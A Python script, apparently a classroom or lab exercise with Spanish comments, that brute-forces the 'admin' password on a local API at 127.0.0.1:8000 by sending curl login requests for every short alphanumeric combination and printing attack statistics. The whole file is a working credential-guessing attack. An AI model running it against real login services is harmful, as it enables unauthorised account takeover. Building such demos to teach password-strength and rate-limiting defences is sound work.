#!/usr/bin/env python3
import time
import subprocess

# Configuración
API_URL = "http://127.0.0.1:8000"
TARGET_USER = "admin"
ALFABETO = "abcdefghijklmnopqrstuvwxyz0123456789"
MAX_LENGTH = 4

# Variables de estadísticas
intentos = 0
tiempo_inicio = 0
password_encontrada = None

def enviar_login(username, password):
    """Envía petición de login con curl"""
    global intentos
    intentos += 1
    
    cmd = f'curl -s -X POST {API_URL}/login -H "Content-Type: application/json" -d \'{{"username":"{username}","password":"{password}"}}\''
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    return "token" in result.stdout or "access_token" in result.stdout

def generar_combinaciones(alfabeto, longitud, prefijo=""):
    """Genera todas las combinaciones de una longitud"""
    if longitud == 0:
        return [prefijo]
    
    resultado = []
    for letra in alfabeto:
        resultado.extend(generar_combinaciones(alfabeto, longitud - 1, prefijo + letra))
    return resultado

def ataque_fuerza_bruta():
    """Ejecuta el ataque de fuerza bruta"""
    global tiempo_inicio, password_encontrada
    
    print("\n" + "="*60)
    print("ATAQUE DE FUERZA BRUTA")
    print("="*60)
    print(f"Usuario: {TARGET_USER}")
    print(f"Alfabeto: {ALFABETO}")
    print(f"Longitud máxima: {MAX_LENGTH}")
    print("="*60 + "\n")
    
    tiempo_inicio = time.time()
    
    # Probar contraseñas de longitud 1 hasta MAX_LENGTH
    for longitud in range(1, MAX_LENGTH + 1):
        print(f"Probando contraseñas de longitud {longitud}...")
        passwords = generar_combinaciones(ALFABETO, longitud)
        
        for pwd in passwords:
            if intentos % 100 == 0:
                print(f"  Intento {intentos}: {pwd}")
            
            if enviar_login(TARGET_USER, pwd):
                password_encontrada = pwd
                print(f"\n¡CONTRASEÑA ENCONTRADA: {pwd}!")
                return
    
    print("\nNo se encontró la contraseña.")

def mostrar_estadisticas():
    """Muestra tabla de estadísticas"""
    tiempo_total = time.time() - tiempo_inicio
    
    print("\n" + "="*60)
    print("ESTADÍSTICAS DEL ATAQUE")
    print("="*60)
    print(f"{'Métrica':<30} {'Valor':<30}")
    print("-"*60)
    print(f"{'Tiempo total':<30} {tiempo_total:.2f} segundos")
    print(f"{'Total de intentos':<30} {intentos}")
    print(f"{'Velocidad':<30} {intentos/tiempo_total:.2f} intentos/seg")
    print(f"{'Contraseña encontrada':<30} {password_encontrada if password_encontrada else 'NO'}")
    print(f"{'Efectividad':<30} {'EXITOSO' if password_encontrada else 'FALLIDO'}")
    print("="*60 + "\n")

if __name__ == "__main__":
    print("\nADVERTENCIA: Solo para fines educativos")
    print("Asegúrate de que la API esté corriendo: python main.py\n")
    input("Presiona ENTER para iniciar el ataque...")
    
    ataque_fuerza_bruta()
    mostrar_estadisticas()